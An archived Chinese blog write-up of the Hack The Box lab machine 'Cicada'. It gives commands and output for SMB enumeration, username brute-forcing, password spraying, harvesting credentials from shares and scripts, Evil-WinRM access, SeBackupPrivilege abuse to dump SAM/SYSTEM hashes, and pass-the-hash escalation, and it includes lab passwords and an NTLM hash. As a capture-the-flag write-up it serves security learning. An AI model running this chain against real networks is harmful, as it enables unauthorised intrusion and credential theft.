---
title: HTB -Cicida
author: Orxiain
blog_name: ORXIAIN. - ISLAND
blog_url: https://orxiain.life/
source_url: https://orxiain.life/blog/htb--cicida-6
published_at: '2025-03-17'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- orxiain
- orxiain island
- cybersecurity
- security research
- web security
- blog
- life notes
- ctf
- reverse engineering
- network security
- HTB Cicada
- SMB弱口令
summary: HTB
license: 版权归原作者所有
content_hash: sha256:c8dcbbd17c5161336b935bcc3bf3214795102bb67adacf7728d09a9b1459b7a2
---

> **原文标题**：HTB -Cicida
> **作者 / 博客**：Orxiain（[ORXIAIN. - ISLAND](https://orxiain.life/)）
> **原文链接**：<https://orxiain.life/blog/htb--cicida-6>
> **发布日期**：2025-03-17 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

Mar 18, 2025

READING

+

# 省流

fscan发现开着smb，扫出来admin弱口令，一个目录下发现默认密码，用msf枚举用户名，结合cme进行密码喷洒发现存在一个账户没改，登入该账户进入DEV目录下发现备份脚本，其中存在域账户密码，winrm登入，最后结合该用户的备份权限获取注册表，导出管理员用户hash，最后用哈希传递完成提权

# Cicada

fscan扫描

![](https://orxiain-1316625240.cos.ap-guangzhou.myqcloud.com/Pic/4ca2eb909b8498e6a7f82b4f96e726b6_MD5.jpeg)

```
[2025-02-28 13:51:06] [INFO] SMB2共享信息 10.10.11.35:445 admin Pass:123456 共享:[ADMIN$ C$ DEV HR IPC$ NETLOGON SYSVOL]
```

用`` `smbmap -H 10.10.11.35 -u guest` ``

![](https://orxiain-1316625240.cos.ap-guangzhou.myqcloud.com/Pic/6503ea51584e5f311345f5a96c45fa6b_MD5.jpeg)

HR目录在访客用户下可读，不过fscan直接把弱口令索出来了

```
[2025-02-28 13:51:13] [SUCCESS] SMB认证成功 10.10.11.35:445 admin:123456
```

使用`` `smbclient //10.10.11.35/HR -U admin` ``登入smb

把那个txt文件 get下来，发现默认密码

现在要做的就是通过smb枚举域内用户名，然后用默认密码爆破

`` `Cicada$M6Corpb*@Lp#nZp!8` ``

用户名这里用msf的`` `scanner/smb/smb_lookupsid` ``模块爆破，账户使用guest（用admin莫名报错）

挑出用户：

```
SMB Lookup SIDs Output
======================

    Type   Name                                     RID
    ----   ----                                     ---
    User   Administrator                            500
    User   Guest                                    501
    User   krbtgt                                   502
    User   CICADA-DC$                               1000
    User   john.smoulder                            1104
    User   sarah.dantelia                           1105
    User   michael.wrightson                        1106
    User   david.orelious                           1108
    User   emily.oscars                             1601

[*] 10.10.11.35: - Scanned 1 of 1 hosts (100% complete)
```

用cme对smb进行枚举

```
crackmapexec smb 10.10.11.35  -u user2.txt -p pass.txt --continue-on-success
```

![](https://orxiain-1316625240.cos.ap-guangzhou.myqcloud.com/Pic/2a2b85ed426a8c5c47389ac039fc61f2_MD5.jpeg)

可以看到michael.wrightson验证成功

继续使用cme，用已知账户枚举其他账户信息（msf好像找不见相关的模块/）

```
crackmapexec smb 10.10.11.35  -u michael.wrightson -p pass.txt --users
```

一个bro把密码写进去了

![](https://orxiain-1316625240.cos.ap-guangzhou.myqcloud.com/Pic/878d28c6ab8d539f513ee5e8fbf1d2ca_MD5.jpeg)

```
cicada.htb\david.orelious aRt$Lp#7t*VQ!3
```

使用这个帐密登入smb的DEV目录，有个ps脚本

```
smbclient //10.10.11.35/DEV -U "david.orelious"
```

get下来分析，是个备份脚本，得到域账户和密码

![](https://orxiain-1316625240.cos.ap-guangzhou.myqcloud.com/Pic/ea32667c5472c8ec77d7a9eb1d9cb032_MD5.jpeg)

```
emily.oscars Q!3@Lp#M6b*7t*Vt
```

连smb发现没权限，用nmap扫5985开着，用evilwinrm直接连

![](https://orxiain-1316625240.cos.ap-guangzhou.myqcloud.com/Pic/e1efccdafec33474593104e934bb62d3_MD5.jpeg)

userflag在桌面

# 提权

查看该用户权限`` `whoami `` ```` /priv``` ````  “

![](https://orxiain-1316625240.cos.ap-guangzhou.myqcloud.com/Pic/29423102f79914939e0200329ccb2185_MD5.jpeg)

那么可以利用已有权限提权

[Windows 提权-SeBackupPrivilege 特权 - 扛枪的书生 - 博客园](https://www.cnblogs.com/kqdssheng/p/18741609)

> 我们来看这样一种场景：我们作为普通的域用户在服务器上获得了立足点，由此开始，我们对备份服务账号进行 Kerberoast 操作，并用破解的凭证登录。接着，我们借助服务账号的 SeBackupPrivilege 特权来获取 SAM/SYSTEM 文件的副本。随后，我们把 SAM/SYSTEM 文件传送到攻击者的机器上，并在本地借助工具导出 SAM/SYSTEM 中的用户哈希值。最后，我们在服务器上实施 PTH (哈希传递攻击)，将权限提升到管理员 shell。
>
> SeBackupPrivilege 特权允许用户对系统中的大部分文件进行备份，哪怕文件的访问控制列表（ACL）并未赋予该用户这种访问权限。因此，攻击者可以通过 SeBackupPrivilege 特权备份整个系统盘，从而直接从创建的备份卷中访问任何文件。

非常可以

`` `net user /domain` ``列举域内用户

```
User accounts for \\

-------------------------------------------------------------------------------
Administrator            david.orelious           emily.oscars
Guest                    john.smoulder            krbtgt
michael.wrightson        sarah.dantelia
The command completed with one or more errors.
```

转储文件

![](https://orxiain-1316625240.cos.ap-guangzhou.myqcloud.com/Pic/622c0032b095ceec5d4030d7e089afe6_MD5.jpeg)

download到本地用impacket的secretdump模块跑hash，命令后面的local代表离线分析

```
impacket-secretsdump -sam sam -system system local
```

```
Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies

[*] Target system bootKey: 0x3c2b033757a49110a9ee680b46e8d620
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:2b87e7c93a3e8a0ea4a581937016f341:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
[-] SAM hashes extraction for user WDAGUtilityAccount failed. The account doesn't have hash information.
[*] Cleaning up...
```

得到NTLM`` `2b87e7c93a3e8a0ea4a581937016f341` ``

PTH直接登入

![](https://orxiain-1316625240.cos.ap-guangzhou.myqcloud.com/Pic/e7a03900108acefe359c037359e0903d_MD5.jpeg)

# Links

[渗透技巧——Windows九种权限的利用](https://3gstudent.github.io/%E6%B8%97%E9%80%8F%E6%8A%80%E5%B7%A7-Windows%E4%B9%9D%E7%A7%8D%E6%9D%83%E9%99%90%E7%9A%84%E5%88%A9%E7%94%A8)

END
